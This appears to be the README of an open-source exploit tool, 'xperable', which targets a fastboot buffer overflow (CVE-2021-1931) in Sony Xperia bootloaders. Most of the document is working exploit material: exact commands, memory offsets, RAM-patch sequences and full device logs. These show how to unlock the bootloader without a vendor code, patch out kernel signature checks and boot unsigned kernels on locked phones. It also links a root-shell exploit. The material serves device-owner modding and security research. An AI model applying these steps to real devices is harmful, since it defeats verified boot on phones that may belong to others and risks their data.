xperable - Xperia ABL fastboot Exploit
======================================

The xperable tool is an exploit leveraging CVE-2021-1931 Android Boot Loader
vulnerability of fastboot usb interface on Sony Yoshino and Tama platforms,
based on Qualcomm Snapdragon 835 (MSM8998) and SDM845 chipsets.
That includes Sony Xperia XZ Premium, Xperia XZ1 and Xperia XZ1 Compact mobile
phones with many region specific models for Yoshino platform.
And Sony Xperia XZ2 / XZ2 Compact / XZ2 Premium / XZ3 with region specific
models for Tama platform.

This fork additionally supports the Sony Xperia 5 II (SOG02, SM8250,
bootloader ``X_Boot_SM8250_LA1.0.1_Q_51``) - see `SM8250 Device Setup
(Xperia 5 II / SOG02)`_ below - and the Sony Xperia XA2 (H3123, SDM630)
on the Oreo bootloader ``X_Boot_SDM630_LA1.0_O_123`` - see `SDM630 Oreo
Setup (Xperia XA2)`_ below. The SOG02 port was developed and device-tested
by the fork author; technical details are in ``docs/SOG02-unlock-writeup.md``
and a porting guide for other models is in ``docs/PORTING-GUIDE.md``.

The exploit achieves arbitrary code execution in fastboot providing arbitrary
memory access via fastboot usb interface to non-secure world RAM regions
in Qualcomm Secondary Bootloader, i.e. XBL (eXtensible Boot Loader) with ABL
(Android Boot Loader), including ability to write to read-only sections.


Features
--------

Currently working features:

- bootloader unlock without Sony unlock code even for devices with bootloader
  *unlock not allowed*, like the Japanese models
- re-lock bootloader to get back into original stock firmware state
- unlock/re-lock this way does not erase Sony DRM device key
- fastboot boot of not signed kernel in bootloader locked state (Tama is wip)
- flexible command line options for experimenting with bootloader runtime
  patching that can be scripted

Android userdata erase is also skipped with unlock/re-lock, but that seems not
to be that useful as the data is not accessible most likely because decryption
fails due to flipped bootloader unlock status - android does not boot, needing
the erase.

Still it is possible for example to do an unlock, boot any android recovery
kernel via ‘fastboot boot’ from usb and then re-lock BL back with following
android boot working with the original userdata content.

Possibility to boot not signed kernel in bootloader locked state from fastboot
can allow for example to boot a rooted stock kernel or boot android recovery
kernel with userdata access after authentication for decryption or even boot
full custom ROM with locked BL.


Limitations
-----------

Using the exploit to re-lock bootloader would not magically restore Sony
DRM device key, i.e. DRM protected functionality would not work with stock
firmware even after bootloader re-lock if the key had been already lost.

Hardware based attestation will get working with stock firmware after re-lock
only if ``persist`` partition is still intact, i.e. it did not get accidentaly
flashed with it's "empty" content from Sony stock firmware, loosing the attest
key this way.


Compilation
-----------

The xperable tool is primarily designed for Linux but it can be compiled for
Windows too. It depends on libusb-1.0 and uses `pe-parse`_ library which comes
as a git submodule with this project.

.. _pe-parse: https://github.com/trailofbits/pe-parse

Clone this repository recursively

::

  $ git clone --recursive https://github.com/j4nn/xperable.git

and use ``make`` to build the tool in Linux. You also need ``cmake`` which
is called from this project's Makefile to build pe-parse library.

The Makefile contains additional targets for cross compilation that can be
selected via ``CROSS_BUILD`` variable setting on make command line, expecting
a cross compilation toolchain as specified in the Makefile.

The exploit needs yoshino LinuxLoader UEFI module as fastboot runtime patch
base. It can be exctracted from ABL of Sony stock firmware bootloader -
`uefi-firmware-parser`_ tool is needed for this. Exctraction is invoked
from the Makefile if needed, reporting what stock firmware files to get
and where to place them.

.. _uefi-firmware-parser: https://github.com/theopolis/uefi-firmware-parser


Yoshino Device Setup
--------------------

The exploit is targetting ``LA2_0_P_114`` bootloader, but it needs XFL
from ``LA1_1_O_77`` version in order to work. While XFL is not directly
used in fastboot mode, ABL customized by Sony verifies XFL integrity
for some reason, influencing bootloader memory layout.
XFL is a linux kernel that provides Sony flash mode (green LED light)
functionality for flashing stock firmware files.

With any newer XFL version the exploit is not able to overflow fastboot
usb buffer into ABL code region, most likely because of bigger XFL size
in all newer bootloader versions. Therefore you need to flash the old XFL
manually from a root shell via dd command to ``xfl`` partition.

In case bootloader is still locked, you can get a temporal root shell using
`bindershell`_ exploit available for Sony stock Android Oreo firmware.
If running a newer firmware, downgrade would be needed requiring userdata
erase, so you may need to backup the phone first.
Please check what firmware versions are supported by bindershell `here`_.

.. _bindershell: https://github.com/j4nn/renoshell/tree/CVE-2019-2215
.. _here: https://github.com/j4nn/renoshell/blob/CVE-2019-2215/jni/offsets.c#L36

After making sure you can get a root shell, flash the ``LA2_0_P_114``
bootloader version using only the ``boot`` subdirectory of the latest
stock firmware available for your phone skipping flash of everything else.

Prepare the old XFL image using ``make boot/xfl-o77.mbn`` command
in this project's directory, following shown instructions to get
required files if missing.

Upload the ``boot/xfl-o77.mbn`` file to the phone using adb or sdcard
and use following command in a root shell to flash it to xfl partition:

::

  # dd if=/sdcard/xfl-o77.mbn of=/dev/block/bootdevice/by-name/xfl

You may need to adjust the location of xfl-o77.mbn in the ``if=`` option
depending on where the file has been copied to. It may be also safer
to use ``sync`` command in addition before rebooting the phone.


Tama Device Setup
-----------------

The exploit is targetting ``LA2_0_P_118`` bootloader of XZ2 / XZ3 devices.
This version of bootloader is present in the newest stock firmware versions
of Japan specific models.

International Tama devices have newer version of bootloader in the latest
firmware versions, so you may need to downgrade in order to use the exploit.
Flash only the ``boot`` subdirectory of 52.0.A.8.50 stock fw version skipping
flash of everything else.

Reliability notes for already-unlocked Tama devices (tested on XZ2C with
``LA2.0_P_118``): the unlocked memory layout places LinuxLoader roughly
``0xb1d000..0xb2d000`` above the USB buffer instead of ``~0x3f7000``. When
``getvar:unlocked`` reports ``yes``, ``xperable -B`` automatically selects
the larger p118 default size ``0xb40f90`` (an explicit ``-s`` still
overrides). p118 test5 also includes working stubs for overwritten low
helpers (strlen/copy/check) so it does not depend on stale i-cache. Reboot
back to fastboot between attempts; a failed attempt can leave stale cached
helper code and make a same-boot retry miss. See
``docs/XZ2C-p118-reliability.md`` for details.


SM8250 Device Setup (Xperia 5 II / SOG02)
------------------------------------------

Supported devices (all tested and confirmed with the same q51 target,
LinuxLoader blob and memory layout ``D = 0x100000``):

- Sony Xperia 5 II **SOG02** (``pdx206``, KDDI/au, SM8250), firmware
  ``58.0.C.11.160``
- Sony Xperia 5 II **XQ-AS62** (SM8250), firmware ``58.0.A.28.51``
- Sony Xperia 5 II **A002SO** (SoftBank JP, SM8250), bootloader from
  ``58.0.D.3.144`` (also confirmed on A002SO cross-flashed to **XQ-AS42**
  ``58.2.A.10.163`` via ``58.0.D.3.144`` boot-only downgrade)

Bootloader version on all:

::

  1320-2827_X_Boot_SM8250_LA1.0.1_Q_51

Other SM8250 models and newer platforms (Xperia 5 III, Xperia 10 series) are
not covered by the q51 target and need a separate port; see
``docs/PORTING-GUIDE.md``. The Xperia 1 II SO-51A is covered by the separate
``q44a`` target below (bootloader ``LA1.0_Q_44-A``).

Unlike the Yoshino p114 target, SOG02 does **not** require an old XFL
downgrade: the exploit works with the stock 58.0 firmware bootloader. Only the
matching LinuxLoader module extracted from the stock bootloader is needed.

The q51 target matches bootloader ``X_Boot_SM8250_LA1.0.1_Q_51`` from the
58.0 firmware. On a phone originally on 58.2.x firmware, the older 58.0
fastboot/bootloader component was flashed first to run the exploit (the 58.0
bootloader does not enforce rollback protection on this path, as tested).
Be careful with downgrading/relocking: relocking after flashing older firmware
can trigger Xperia rollback protection and reject the older firmware before
Android or userdata loads (see Recovery below).

Firmware files and blobs
^^^^^^^^^^^^^^^^^^^^^^^^

Sony firmware-derived binaries are not shipped in this repository (they are
proprietary Sony firmware and are listed in ``.gitignore``). The Makefile
extracts ``LinuxLoader-q51.pe`` from a user-supplied stock bootloader:

- Obtain stock firmware ``58.0.C.11.160`` for SOG02 (or ``58.0.A.28.51``
  for XQ-AS62; the extracted LinuxLoader PE is the same).
- Place its ``boot.zip`` in a ``58.0.C.11.160/`` directory (or place
  ``bootloader_X_BOOT_SM8250_LA1_0_1_Q_51_X-FLASH-ALL-2389.sin`` or the
  ``*-5EDA.sin`` variant in ``boot/``), then run ``make LinuxLoader-q51.pe``.
  This requires ``uefi-firmware-parser``. Both the 2389 and 5EDA bootloader
  variants extract the same PE hash.
- XQ-AS62 users can likewise extract the PE from their own 58.0.A.28.51
  bootloader (place its ``bootloader_X_BOOT_SM8250_LA1_0_1_Q_51_X-FLASH-ALL-*.sin``
  in ``boot/`` and run ``make Q51_SIN=boot/<name>.sin LinuxLoader-q51.pe``), or
  use any copy matching the hash below, and place it in the repository root.
- Alternatively place an already extracted ``LinuxLoader-q51.pe`` in the
  repository root. Expected SHA-256 of the verified PE:
  ``a4402fad027e0ef4d7ab63e417778c8a9a15eb862016edaf5a1faa440f7c93f9``.

The XFL blob linked from the XDA thread / SourceForge is for the Yoshino
p114 setup only and is not needed for SOG02. Keeping firmware blobs out of
the git repository follows upstream practice and avoids redistributing Sony
binaries from the GPL source tree; prebuilt tools may be offered separately
(for example as release assets) while the firmware module is extracted
locally from stock firmware.

Usage on SOG02
^^^^^^^^^^^^^^

The SOG02 flow uses the standard explicit xperable commands (the same
two-step style as XZ1/XZ2):

::

  # 1. Patch LinuxLoader in RAM (target defaults: offset=0x80004, size=0x105000;
  #    -o/-s may override them if needed)
  $ ./xperable -v -v -v -V -V -B -U -4

  # 2. Only after test4 reports "patched successfully", send unlock + reboot.
  #    Do not reboot between these steps (the RAM patch is volatile).
  $ ./xperable -c "oem unlock Y" -1 -c reboot -1

You will normally see one 5-second timeout after the first large transfer;
the tool retries with a short command and receives the ``DATA`` marker, then
reports ``Got LinuxLoader base addr ...`` and ``patched successfully``. After
the reboot verify with::

  $ ./xperable -A
  unlocked:yes
  secure:no

See ``docs/SOG02-unlock-writeup.md`` for the technical details, verified
addresses, reliability test results and caveats (including the possible need
to erase userdata if Android cannot decrypt old data after unlock).


Recovery: "device is corrupt" / Android will not boot
^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^

There are two distinct causes on Xperia 5 II:

1. **Rollback/downgrade protection (firmware version check).** Newer Xperia
   bootloaders enforce rollback protection using the vbmeta rollback index.
   If older firmware is installed (for example downgrading from Android
   11/12 to Android 10), the bootloader can reject it before Android or
   userdata is loaded, showing "Your device is corrupt". Erasing
   metadata/userdata does **not** bypass this.

   Tested sequence leading to this state: original 58.2.x firmware -> flash
   older 58.0 fastboot/bootloader -> unlock via q51 exploit -> flash older
   firmware -> relock. After the relock, the older firmware was rejected by
   rollback protection before userdata. The generic community
   "unlock -> flash older -> relock to reset vbmeta index" trick did **not**
   clear this with the exploit's direct-state relock path on SOG02.

   Recovery: flash firmware whose version/rollback index is at least the
   originally installed version (for example restore the 58.2.x stock
   firmware the phone came with) using Newflasher / Emma / Xperia Companion.
   Do not rely on the patched ``oem unlock X`` relock to reset the rollback
   index.

2. **Unbootable slot / userdata encryption metadata mismatch.** The exploit
   skips Sony's normal userdata erase. After unlock/re-lock toggling, old
   encrypted userdata may not decrypt; boot failures can mark the active slot
   unbootable. On SOG02 the following recovered this state:

   ::

     $ fastboot set_active a          # clears slot-unbootable
     $ fastboot reboot fastboot       # fastbootd (userspace fastboot)
     $ fastboot erase metadata        # if needed: fastboot erase userdata

   This invalidates the old encrypted userdata (data loss) and lets Android
   start fresh. It does not bypass rollback protection in case 1. To keep old
   data before toggling state, return to locked state with the same q51
   exploit's ``oem unlock X`` first. If you flashed or booted modified
   boot/vbmeta images, also restore stock firmware matching the installed
   build.


SM8250 Device Setup (Xperia 1 II / SO-51A, q44a)
------------------------------------------------

The ``q44a`` target supports the Sony Xperia 1 II docomo **SO-51A**
(``pdx203``, SM8250) bootloader
``1320-2827_X_Boot_SM8250_LA1.0_Q_44-A`` from firmware ``58.0.B.8.107``
(Android 10). Verified on device (2026-12-29).

The latest SO-51A firmware (``58.2.B.0.520``) ships bootloader
``..._LA2.0.1_S_204``, which uses 16 MB fastboot RX/TX buffers and cannot be
reached with the exploit. To use q44a, flash only the ``boot/`` directory of
``58.0.B.8.107`` (bootloader-only flash via Newflasher in flash mode), reboot
into the Q-44-A fastboot and run the standard two-step flow below.

Firmware files and blobs
^^^^^^^^^^^^^^^^^^^^^^^^

Sony firmware-derived binaries are not shipped in this repository. Extract
``LinuxLoader-q44a.pe`` from the SO-51A ``58.0.B.8.107`` bootloader: place
``bootloader_X_BOOT_SM8250_LA1_0_Q_44_A_X-FLASH-ALL-A4E9.sin`` (or the
``*-85E3.sin`` / ``*-5DC1.sin`` variants) in ``boot/`` and run
``make LinuxLoader-q44a.pe`` (override with
``make Q44A_SIN=boot/<name>.sin LinuxLoader-q44a.pe``). Expected SHA-256 of
the verified PE:
``57bf62243506531bc8681064a8b6655683d26234086e0dccd98edba8c72515a0``.

Usage on SO-51A
^^^^^^^^^^^^^^^

::

  # 1. Distance probe (expect distance = 0x104904, D = 0x100000)
  $ ./xperable -B -U -3

  # 2. Reboot into a fresh fastboot. test3 fills the low LinuxLoader region
  #    (RVA 0x0..0x4fff) with probe blocks, sets state+0x38 (0xb3f88) to the
  #    module base and leaves its 0x4904 block in the i-cache, so test4 must
  #    NOT run in the same boot as test3 or as a previous (failed) attempt.
  $ fastboot reboot-bootloader   # may boot Android here; then: adb reboot bootloader
                                 # or force reboot (Power+VolUp), hold VolUp for fastboot

  # 3. Patch LinuxLoader in RAM (defaults: offset=0x80004, size=0x105000)
  $ ./xperable -v -v -v -V -V -B -U -4

  # 4. Only after "patched successfully": unlock + reboot (do not reboot
  #    in between, the RAM patch is volatile)
  $ ./xperable -c "oem unlock Y" -1 -c reboot -1

The 5-second ``Operation timed out`` message after the first large transfer
is expected: the tool retries with the short ``download:`` command and should
receive the ``DATA`` marker (``Got LinuxLoader base addr ...``). If that
retry is answered with ``FAIL`` instead, the fastboot session is most likely
stale (test4 ran in the same boot as test3, or in a boot with an earlier
failed test4 attempt): reboot into a fresh fastboot and run ``-4`` directly,
without ``-3``.

After the reboot ``./xperable -A`` reports ``unlocked:yes`` / ``secure:no``.
As with q51, the exploit skips Sony's userdata erase; old encrypted userdata
may not decrypt after unlock, in which case erase ``metadata`` /
``userdata`` or reflash full stock firmware. Do not relock after downgrading:
rollback protection applies and the q44a relock path on the unlocked memory
layout is untested. See ``docs/q44a-port-static-notes.md`` for the derived
constant table and the device verification log.


SDM630 Oreo Setup (Xperia XA2)
------------------------------

The ``xa2o`` target supports the Sony Xperia XA2 (H3123) Oreo bootloader
``1310-0301_X_Boot_SDM630_LA1.0_O_123`` (firmware ``50.1.A.13.123``).
On hardware the USB buffer to LinuxLoader distance is deterministic
``D = 0x100000`` (same for locked and unlocked state), with first-phase
size ``0x106000`` and LinuxLoader payload size ``0xe0000``.

Like the other targets it needs the matching ``LinuxLoader-xa2o.pe`` blob
(extracted from the Oreo bootloader; not committed to git, listed in
``.gitignore``). Expected SHA-256 of the verified PE:
``9f11569778a1fd7531ab457abae69c8e7eb07495f3246cea6be18eafd8a5b8c1``.

Usage is the same two-step flow as SOG02 (see the commands above), with
the Oreo bootloader selected by ``xperable -B``::

  $ ./xperable -v -V -B -U -4
  $ ./xperable -c "oem unlock Y" -1 -c reboot -1

``oem unlock X`` re-locks and ``oem unlock Y`` unlocks. The fastboot
``getvar unlocked`` value is registered at boot, so reboot before checking
the new state. The target includes the Oreo-specific cache-maintenance hook
at ``0x20b48`` -> code cave ``0xdf600`` needed to make patched code
reliable on this bootloader; technical details and anchors are in
``docs/STATIC-ANALYSIS-new-devices.md``. The Pie bootloader
(``X_Boot_SDM630_LA3.0_P_38``) on the same phone is not reachable with this
exploit (LinuxLoader is beyond the 16 MB receive cap).


Command Line Options
--------------------

The xperable tool interprets command line options shown bellow, immediately
executing each of them as they appear, allowing to craft bootloader runtime
patching scripts.

::

  $ ./xperable -h

  xperable - Xperia ABL fastboot Exploit
  (  https://github.com/j4nn/xperable  )

  usage: ./xperable [-h] [-v] [-q] [-V] [-Q] [-A] [-B] [-U]
                    [-b maxsize] [-t timeout] [-o offset] [-s size]
                    [-c command] [-x] [-0] [-1] [-2] [-3] [-4]
                    [-5] [-6] [-7] [-8] [-9] [-C cmdline]
                    [-l] [-m] [-a addr] [-M module]
                    [-r] [-O file] [-I file] [-w]
                    [-P file] [-p patch]

    -h            show this help and exit
    -v            increase fastboot usb communication verbosity
    -q            lower fastboot usb communication verbosity
    -V            increase verbosity of the exploit itself
    -Q            lower verbosity of the exploit
    -A            do 'fastboot getvar all' with filtered output
    -B            do 'fastboot getvar version-bootloader' command
    -U            do 'fastboot getvar unknown' command
    -b maxsize    set usb chunk max size to use with all transfers
    -t timeout    set usb transfer timeout in ms, 5000 by default
    -o offset     set offset parameter used in exploit test cases
    -s size       set size parameter used with other options
    -c command    set fastboot command string
    -x            use extended version of abl patch
    -0            basic test case to try to crash ABL LinuxLoader
    -1            do previously set fastboot command
    -2            try to return buffer offset distance to code hit
    -3            similar as -2 option but using alternative method
    -4            do full ABL LinuxLoader patching exploit
    -5            similar as -4 option but using alternative method
    -6            patch signature verification in VerifiedBootDxe
    -7            fake unlock via 'green' -> 'orange' in kcmdline
    -8            patch boot command to use two kernel images
    -9            experimental stuff to test patch level override
    -l            read out bootloader log from RAM, needs -4/-5 first
    -m            list XBL UEFI modules with their base addresses
    -a addr       set address used with BL RAM read and write options
    -M module     set address for RAM r/w to base addr of UEFI module
    -r            read 'size' block of bytes from 'addr' base in BL
    -O file       write 'size' of bytes from tool's buffer to 'file'
    -I file       read 'file' into tool's buffer setting 'size' too
    -w            write 'size' block of bytes to 'addr' base in BL
    -P file       load PE file to tool's buffer doing relocation
                  to 'addr' base, setting 'size' to code boundary,
                  applying -4/-5 patch in case of LinuxLoader fname
    -p patch      apply specified 'patch' sequence to tool's buffer

  'patch' is one or more 'subpatch' delimited by comma character
  'subpatch' is 'hexoffs' 'patchseq' pair delimited by one of ':/%@'
  characters specifying size or form of each element of 'patchseq'
  'patchseq' is list of hex values delimited by comma character

  There is following meaning of 'hexoffs' and 'patchseq' delimiter:
    :             'patchseq' hex values are byte values
    /             'patchseq' hex values are 32 bit values
    %             'patchseq' hex values are 32 bit to be byte swapped
    @             'patchseq' hex values are 64 bit values


Usage Examples
--------------

It may be possible to use defaults preset in the exploit when testing
with **Xperia XZ1 Compact (G8441)**, like this:

::

  $ ./xperable -B -U -4
  version-bootloader: 1306-5035_X_Boot_MSM8998_LA2.0_P_114
  [+] Starting test4 size = 0xf3f880, offset = 0x30, payloadsize = 0xe7000
  [+] Got LinuxLoader base addr 0x98dc0000 (0xa9ed1111)
  [+] LinuxLoader @ 0x98dc0000 patched successfully (usb buff @ 0x97e85000, distance = 0x00f3b000)

  $ ./xperable -l | grep -w 'BOOT\|XBOOT\|Build'
  [+] Print log buffer, logbuf_pos = 0x0000, length = 0x24ca:
  UEFI Ver    : 4.2.190723.BOOT.XF.1.2.2.c1-00023-M8998LZB-1.209796.1
  Build Info  : 64b Jul 23 2019 16:44:00
  UEFI Ver   : 4.2.190723.BOOT.XF.1.2.2.c1-00023-M8998LZB-1.209796.1
  Loader Build Info: Jul 23 2019 16:47:39
  XBOOT (1306-5035_X_Boot_MSM8998_LA2.0_P_114)
  Fastboot Build Info: Jul 23 2019 16:47:34

With the above ``-4`` done succesfully bootloader can be unlocked (aka Y)
or re-locked (aka X) in following way:

::

  $ ./xperable -c "oem unlock Y" -1 -c reboot -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'oem unlock Y'
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot'

  $ ./xperable -c "oem unlock X" -1 -c reboot -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'oem unlock X'
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot'

Following examples show testing with **Xperia XZ1 Dual SIM (G8342)**.
Test if we can get fastboot code execution with usb buffer overflow
into an infinite loop fully hanging fastboot.

::

  $ ./xperable -v -V -B -U -s 0xfff000 -0
        {00000019->00000019:OK} "getvar:version-bootloader"
        {00000040<-00000028:OK} "OKAY1306-5035_X_Boot_MSM8998_LA2.0_P_114"
  version-bootloader: 1306-5035_X_Boot_MSM8998_LA2.0_P_114
  [.] Using p114 xperable target (offset = 0x30, size = 0xf3f800)
        {0000000e->0000000e:OK} "getvar:unknown"
        {00000040<-0000001d:OK} "FAILGetVar Variable Not found"
  [+] Starting test0 size = 0x00fff000, offset = 0x00000030, cmd = 'download:00000010'
    00000000-0000002c: [ 00 00 40 94 ]
    00000030-00ffeffc: [ 00 00 00 14 ]
        {00fff000->00fff000:OK} "download:00000010.@...@...@...@...@...@...@...@................."
        {00000040<-00000000:TO} ""
  [!] libusb_bulk_transfer failed: Operation timed out ep=0x81 len=0x0040 size=0x0040
  [!] fbusb_bufcmd_resp recv failed (rspsz=0x0040)
        {00000011->00000011:OK} "download:00000010"
        {00000040<-00000000:TO} ""
  [!] libusb_bulk_transfer failed: Operation timed out ep=0x81 len=0x0040 size=0x0040
  [!] fbusb_bufcmd_resp recv failed (rspsz=0x0040)
  [.] Finished test0: res = -1

  $ ./xperable -c reboot-bootloader -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot-bootloader'
  [!] libusb_bulk_transfer failed: Operation timed out ep=0x01 len=0x0011 size=0x0011
  [!] fbusb_bufcmd send failed: reqsz=0x11 res=0xffffffff
  [!] libusb_bulk_transfer failed: Operation timed out ep=0x01 len=0x0011 size=0x0011
  [!] fbusb_bufcmd send failed: reqsz=0x11 res=0xffffffff

Not responding to ``reboot-bootloader`` fastboot command most likely confirms
hanging code execution. Force reboot by holding power with Vol+ buttons together,
then holding only Vol+ in order to boot back into fastboot.

Now try to find a working buffer overflow size with test case ``-2``.
Binary seach may be used in order to narrow down the range.

::

  $ ./xperable -v -V -B -U -s 0xf30080 -2
        {00000019->00000019:OK} "getvar:version-bootloader"
        {00000040<-00000028:OK} "OKAY1306-5035_X_Boot_MSM8998_LA2.0_P_114"
  version-bootloader: 1306-5035_X_Boot_MSM8998_LA2.0_P_114
  [.] Using p114 xperable target (offset = 0x30, size = 0xf3f800)
        {0000000e->0000000e:OK} "getvar:unknown"
        {00000040<-0000001d:OK} "FAILGetVar Variable Not found"
  [+] Starting test2 size = 0xf30080, offset = 0x30, cmd = 'download:00000010'
        {00f30080->00f30080:OK} "download:00000010..............................................."
        {00000040<-0000000d:OK} "DATA00000010."
        {00000010->00000010:OK} "AAAAAAAAAAAAAAAA"
        {00000040<-00000004:OK} "OKAY"
  [+] test2 not hit: response = ''

  $ ./xperable -c reboot-bootloader -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot-bootloader'

As it did not hit, try with bigger size:

::

  $ ./xperable -v -V -B -U -s 0xf60080 -2
        {00000019->00000019:OK} "getvar:version-bootloader"
        {00000040<-00000028:OK} "OKAY1306-5035_X_Boot_MSM8998_LA2.0_P_114"
  version-bootloader: 1306-5035_X_Boot_MSM8998_LA2.0_P_114
  [.] Using p114 xperable target (offset = 0x30, size = 0xf3f800)
        {0000000e->0000000e:OK} "getvar:unknown"
        {00000040<-0000001d:OK} "FAILGetVar Variable Not found"
  [+] Starting test2 size = 0xf60080, offset = 0x30, cmd = 'download:00000010'
        {00f60080->00f60080:OK} "download:00000010..............................................."
        {00000040<-00000000:IO} ""
  [!] libusb_bulk_transfer failed: Input/Output Error ep=0x81 len=0x0040 size=0x0040
  [!] fbusb_bufcmd_resp recv failed (rspsz=0x0040)
        {00000011->00000000:IO} ""
  [!] libusb_bulk_transfer failed: Input/Output Error ep=0x01 len=0x0011 size=0x0011
  [!] fbusb_bufcmd send failed: reqsz=0x11 res=0xffffffff
  [!] test2 failed: response = ''

It crashed and rebooted - be quick to hold Vol+ key to get back to fastboot
mode. One more try with size in the middle:

::

  $ ./xperable -v -V -B -U -s 0xf48080 -2
        {00000019->00000019:OK} "getvar:version-bootloader"
        {00000040<-00000028:OK} "OKAY1306-5035_X_Boot_MSM8998_LA2.0_P_114"
  version-bootloader: 1306-5035_X_Boot_MSM8998_LA2.0_P_114
  [.] Using p114 xperable target (offset = 0x30, size = 0xf3f800)
        {0000000e->0000000e:OK} "getvar:unknown"
        {00000040<-0000001d:OK} "FAILGetVar Variable Not found"
  [+] Starting test2 size = 0xf48080, offset = 0x30, cmd = 'download:00000010'
        {00f48080->00f48080:OK} "download:00000010..............................................."
        {00000040<-00000012:OK} "f46eb0-vxyzf46eb0-"
  [+] test2 succeeded: distance = 0xf46eb0 + 0x00 (offset was 0x30)

  $ ./xperable -c reboot-bootloader -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot-bootloader'

Add 0x29d0 to the reported distance and use that size with ``-4`` test case:

::

  $ ./xperable -v -V -B -U -s 0xf49880 -4
        {00000019->00000019:OK} "getvar:version-bootloader"
        {00000040<-00000028:OK} "OKAY1306-5035_X_Boot_MSM8998_LA2.0_P_114"
  version-bootloader: 1306-5035_X_Boot_MSM8998_LA2.0_P_114
  [.] Using p114 xperable target (offset = 0x30, size = 0xf3f800)
        {0000000e->0000000e:OK} "getvar:unknown"
        {00000040<-0000001d:OK} "FAILGetVar Variable Not found"
  [.] Code boundary of LinuxLoader-p114.pe is 0x000e7000
  [+] Starting test4 size = 0xf49880, offset = 0x30, payloadsize = 0xe7000
        {00f49880->00f49880:OK} "download:000e7010...................................@u@.N5O)...."
        {00000040<-0000000d:OK} "DATA........."
  [+] Got LinuxLoader base addr 0x98dbe000 (0xa9ecf111)
        {000e7000->000e7000:OK} "MZ..........................................................X..."
        {00000040<-00000004:OK} "OKAY"
        {00000008->00000008:OK} "flash:fb"
        {00000040<-00000017:OK} "FAIL98DBE000/97E79000.."
  [+] LinuxLoader @ 0x98dbe000 patched successfully (usb buff @ 0x97e79000, distance = 0x00f45000)

With locked bootloader ``fastboot boot`` command is not allowed, test that:

::

  $ ./xperable -A
  unlocked:no
  version-baseband:1307-7471_47.2.A.11.228
  version-bootloader:1306-5035_X_Boot_MSM8998_LA2.0_P_114
  secure:yes
  product:G8342

  $ ./xperable -v -V -I twrp-poplar.img -1 -c boot -1
  [+] Starting test1 size = 0x025f4000, offset = 0xffffffff, cmd = 'download:025f4000'
        {00000011->00000011:OK} "download:025f4000"
        {00000040<-0000000d:OK} "DATA025f4000."
        {01000000->01000000:OK} "ANDROID!.........?o.........................<&]................."
        {01000000->01000000:OK} "...B.=..#.#..+.}Y..5.......G}D..#..q?....%_..m..)<...N...{.....t"
        {005f4000->005f4000:OK} "`...................@.C..A.........!f....L.....+.y.r.........).."
        {00000040<-00000004:OK} "OKAY"
  [.] Finished test1: res = 0
  [+] Starting test1 size = 0x025f4000, offset = 0xffffffff, cmd = 'boot'
        {00000004->00000004:OK} "boot"
        {00000040<-00000017:OK} "FAILCommand not allowed"
  Command not allowed
  [.] Finished test1: res = 1

Runtime patch it (being in successful ``-4`` state) and test ``fastboot boot`` again:

::

  $ ./xperable -M LinuxLoader -P LinuxLoader-p114.pe -p 286DC%1f2003d5 -w
  [+] Loaded LinuxLoader-p114.pe (res=1052672, size=946176), applied LinuxLoader patch

  $ ./xperable -M VerifiedBootDxe -s 0xc000 -r -p 25FC%3d000014 -w

  $ ./xperable -v -V -I twrp-poplar.img -1 -c boot -1
  [+] Starting test1 size = 0x025f4000, offset = 0xffffffff, cmd = 'download:025f4000'
        {00000011->00000011:OK} "download:025f4000"
        {00000040<-0000000d:OK} "DATA025f4000."
        {01000000->01000000:OK} "ANDROID!.........?o.........................<&]................."
        {01000000->01000000:OK} "...B.=..#.#..+.}Y..5.......G}D..#..q?....%_..m..)<...N...{.....t"
        {005f4000->005f4000:OK} "`...................@.C..A.........!f....L.....+.y.r.........).."
        {00000040<-00000004:OK} "OKAY"
  [.] Finished test1: res = 0
  [+] Starting test1 size = 0x025f4000, offset = 0xffffffff, cmd = 'boot'
        {00000004->00000004:OK} "boot"
        {00000040<-00000004:OK} "OKAY"
  [.] Finished test1: res = 0

Not signed android kernel booted in bootloader locked state. The above patch
to allow ``fastboot boot`` in bootloader locked state is already integrated
in the exploit - it can be enabled by ``-x`` option used within the ``-4`` run.
The patch of VerifiedBootDxe to skip image signature verification is implemented
with ``-6`` test case. Not signed kernel can be booted from fastboot right after
that:

::

  $ ./xperable -c reboot-bootloader -1
  [+] Starting test1 size = 0xffffffff, offset = 0xffffffff, cmd = 'reboot-bootloader'

  $ ./xperable -B -U -s 0xf49880 -x -4 -6
  version-bootloader: 1306-5035_X_Boot_MSM8998_LA2.0_P_114
  [+] Starting test4 size = 0xf49880, offset = 0x30, payloadsize = 0xe7000
  [+] Got LinuxLoader base addr 0x98db9000 (0xa9eca111)
  [+] LinuxLoader @ 0x98db9000 patched successfully (usb buff @ 0x97e74000, distance = 0x00f45000)
  [+] Starting test6
  [+] VerifiedBootDxe @ 0x9b2f0000 patched successfully

  $ ./xperable -I twrp-poplar.img -1 -c boot -1
  [+] Starting test1 size = 0x025f4000, offset = 0xffffffff, cmd = 'download:025f4000'
  [+] Starting test1 size = 0x025f4000, offset = 0xffffffff, cmd = 'boot'



It may be possible to use defaults preset in the exploit when testing
with **Xperia XZ2 (H8266)**, like this:

::

  $ ./xperable -B -U -5
  version-bootloader: 1310-7079_X_Boot_SDM845_LA2.0_P_118
  [+] Starting test5 size = 0x400f90, offset = 0x2a7000, payloadsize = 0xfb000
  [+] Got LinuxLoader base addr 0x988c1000 (0x988f3278)
  [+] LinuxLoader @ 0x988c1000 patched successfully (usb buff @ 0x984c7000, distance = 0x003fa000)

  $ ./xperable -l | grep -w 'BOOT\|XBOOT\|Build'
  [+] Print log buffer, logbuf_pos = 0x0000, length = 0x3354:
  S - QC_IMAGE_VERSION_STRING=BOOT.XF.2.0-00364-SDM845LZB-1
  UEFI Ver    : 5.0.180827.BOOT.XF.2.0-00364-SDM845LZB-1
  Build Info  : 64b Aug 27 2018 18:24:43
  Loader Build Info: Aug 27 2018 18:27:12
  XBOOT (1310-7079_X_Boot_SDM845_LA2.0_P_118)
  Fastboot Build Info: Aug 27 2018 18:27:10

